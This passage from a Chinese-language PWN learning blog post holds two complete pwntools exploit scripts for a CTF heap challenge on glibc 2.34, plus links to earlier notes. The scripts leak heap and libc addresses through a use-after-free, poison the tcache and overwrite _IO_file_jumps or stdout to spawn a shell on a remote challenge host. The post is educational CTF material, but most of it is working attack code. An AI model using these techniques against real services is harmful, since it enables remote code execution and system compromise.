最后在执行`edit`结束时的`puts("Done")`就可以触发`_IO_OVERFLOW(stdout, EOF)`，执行`system("/bin/sh")`

具体的可以看下面的Exp

# 参考Exp

## 调one_gadget的Exp

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = False
AUTOGDB = True
DEBUG = False
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./pwn', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./../../libc/malloc-2.34')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28144)

def add():
    r.sendlineafter(b'Choice: ', b'1')
    sleep(T)

def delete(idx):
    r.sendlineafter(b'Choice: ', b'2')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'Choice: ', b'3')
    r.sendlineafter(b'Idx: \n', str(idx).encode())
    return r.recvuntil(b'\nDone', drop=True)

def edit(idx, content):
    r.sendlineafter(b'Choice: ', b'4')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    #r.sendlineafter(b'Size: ', str(size).encode())
    r.sendlineafter(b'Size: ', str(len(content)).encode())
    r.sendafter(b'Content: ', content)
    sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
add()   # 0
delete(0)
#AUTOGDB and g.execute('b malloc.c:3068') and sleep(T)
heap_base = u64(show(0).ljust(8, b'\x00')) << 12
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr):
    return (heap_base >> 12) ^ ptr

edit(0, '0' * 8)
tcache_key = show(0)[8:]
print(f'{tcache_key.hex() = }')

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for _ in range(8):
    add()   # 1 - 8
add()   # 9, split top_chunk

for i in range(1, 7+1):
    delete(i)
delete(8)
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
if DEBUG:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x3ddcc0   # debug
else:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x1f2cc0
print(f'{hex(libc_base) = }')

'''
pwndbg> p _IO_file_jumps
$1 = {
  __dummy = 0,
  __dummy2 = 0,
  __finish = 0x7fa11a22c60e <_IO_new_file_finish>,
  __overflow = 0x7fa11a22cecb <_IO_new_file_overflow>,
  __underflow = 0x7fa11a22cc20 <_IO_new_file_underflow>,    <=
  ... ...
}
'''
AUTOGDB and g.execute('p "write IO_file_jumps"') and sleep(T)
if DEBUG:
    libc = ELF('libc-2.34-debug.so')    # debug
else:
    libc = ELF('libc.so')
#libc_free_hook = libc_base + libc.symbols['__free_hook']   # history
libc_IO_file_jumps = libc_base + libc.symbols['_IO_file_jumps']
libc_IO_new_file_finish = libc_base + libc.symbols['_IO_new_file_finish']
libc_system = libc_base + libc.symbols['system']
print(f'{hex(libc_IO_file_jumps) = }')
print(f'{hex(PROTECT_PTR(libc_IO_file_jumps)) = }')
assert libc_IO_file_jumps & 0b1111 == 0
#edit(7, p64(PROTECT_PTR(libc_IO_file_jumps + 0x10)))   # e->key = 0, e->key => _IO_new_file_overflow
edit(7, p64(PROTECT_PTR(libc_IO_file_jumps)))           # e->key => dummy
AUTOGDB and g.execute('bins') and sleep(T)

add()   # 10
#AUTOGDB and g.execute('b malloc.c:3080') and sleep(T)
add()   # 11
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)

'''
0xda861 execve("/bin/sh", r13, r12)
constraints:
  [r13] == NULL || r13 == NULL || r13 is a valid argv
  [r12] == NULL || r12 == NULL || r12 is a valid envp

0xda864 execve("/bin/sh", r13, rdx)							<=
constraints:
  [r13] == NULL || r13 == NULL || r13 is a valid argv
  [rdx] == NULL || rdx == NULL || rdx is a valid envp

0xda867 execve("/bin/sh", rsi, rdx)
constraints:
  [rsi] == NULL || rsi == NULL || rsi is a valid argv
  [rdx] == NULL || rdx == NULL || rdx is a valid envp
'''
libc_ogg = libc_base + 0xda864
AUTOGDB and g.execute(f'b *{hex(libc_ogg)}') and sleep(T)
AUTOGDB and g.execute('p _IO_file_jumps') and sleep(T)
edit(11, p64(0) + p64(0) + p64(libc_IO_new_file_finish) + p64(libc_ogg))
AUTOGDB and g.execute('p _IO_file_jumps') and sleep(T)

'''
*RDX  0x7fa2f299d960 (_IO_helper_jumps) ◂— 0
*RSI  0xffffffff
*R12  0x55f995925004 ◂— 0x706d4500656e6f44 /* 'Done' */
*R13  0x7fa2f299e560 (__GI__IO_file_jumps) ◂— 0
'''

r.interactive()
r.close()
```

## 调system的Exp

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = False
AUTOGDB = True
DEBUG = False
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./pwn', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28648)

def add():
    r.sendlineafter(b'Choice: ', b'1')
    sleep(T)

def delete(idx):
    r.sendlineafter(b'Choice: ', b'2')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'Choice: ', b'3')
    r.sendlineafter(b'Idx: \n', str(idx).encode())
    return r.recvuntil(b'\nDone', drop=True)

def edit(idx, content):
    r.sendlineafter(b'Choice: ', b'4')
    r.sendlineafter(b'Idx: ', str(idx).encode())
    #r.sendlineafter(b'Size: ', str(size).encode())
    r.sendlineafter(b'Size: ', str(len(content)).encode())
    r.sendafter(b'Content: ', content)
    sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
add()   # 0
delete(0)
heap_base = u64(show(0).ljust(8, b'\x00')) << 12
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr):
    return (heap_base >> 12) ^ ptr

edit(0, '0' * 8)
tcache_key = show(0)[8:]
print(f'{tcache_key.hex() = }')

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for _ in range(8):
    add()   # 1 - 8
add()   # 9, split top_chunk

for i in range(1, 7+1):
    delete(i)
delete(8)
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
if DEBUG:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x3ddcc0   # debug
else:
    libc_base = u64(show(8).ljust(8, b'\x00')) - 0x1f2cc0
print(f'{hex(libc_base) = }')

AUTOGDB and g.execute('p "write /bin/sh to _IO_2_1_stdout_"') and sleep(T)
if DEBUG:
    libc = ELF('libc-2.34-debug.so')    # debug
else:
    libc = ELF('libc.so')
#libc_free_hook = libc_base + libc.symbols['__free_hook']   # history
libc_IO_file_jumps = libc_base + libc.symbols['_IO_file_jumps']
libc_IO_new_file_finish = libc_base + libc.symbols['_IO_new_file_finish']
libc_system = libc_base + libc.symbols['system']
libc_stdout = libc_base + libc.symbols['_IO_2_1_stdout_']

print(f'{hex(libc_stdout) = }')
assert libc_stdout & 0b1111 == 0
edit(7, p64(PROTECT_PTR(libc_stdout)))
AUTOGDB and g.execute('bins') and sleep(T)

AUTOGDB and g.execute('hexdump &_IO_2_1_stderr_ 0x100') and sleep(T)
add()   # 10
add()   # 11
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
#edit(11, b'/bin/sh\x00')     # stuck in read if edit here
AUTOGDB and g.execute('hexdump &_IO_2_1_stdout_') and sleep(T)

'''
pwndbg> p _IO_file_jumps
$1 = {
  __dummy = 0,
  __dummy2 = 0,
  __finish = 0x7fa11a22c60e <_IO_new_file_finish>,
  __overflow = 0x7fa11a22cecb <_IO_new_file_overflow>,
  __underflow = 0x7fa11a22cc20 <_IO_new_file_underflow>,    <=
  ... ...
}
'''
AUTOGDB and g.execute('p "write system to _IO_file_jumps"') and sleep(T)
print(f'{hex(libc_IO_file_jumps) = }')
assert libc_IO_file_jumps & 0b1111 == 0
delete(10)
edit(10, p64(PROTECT_PTR(libc_IO_file_jumps)))           # e->key => dummy
AUTOGDB and g.execute('bins') and sleep(T)

add()   # 12
add()   # 13
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)

edit(13, p64(0) + p64(0) + p64(libc_IO_new_file_finish) + p64(libc_system))     # system will not stuck
#AUTOGDB and g.execute('b *$rebase(0x1285)') and sleep(T)
edit(11, b'/bin/sh\x00')     # stuck? system!

r.interactive()
r.close()
```

# 历史笔记

- [PWN学习笔记vol.0 —— 复健与HNCTF 2022 WEEK4的ez_uaf](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)
- [PWN学习笔记vol.1 —— Tcache、setcontext和CISCN 2021初赛的silverwolf](https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext/)
- [PWN学习笔记vol.2 —— Off by one、Unlink和巅峰极客 2022的smallcontainer](https://tover.xyz/p/PWN-Note-2-Off-by-One-and-Unlink/)
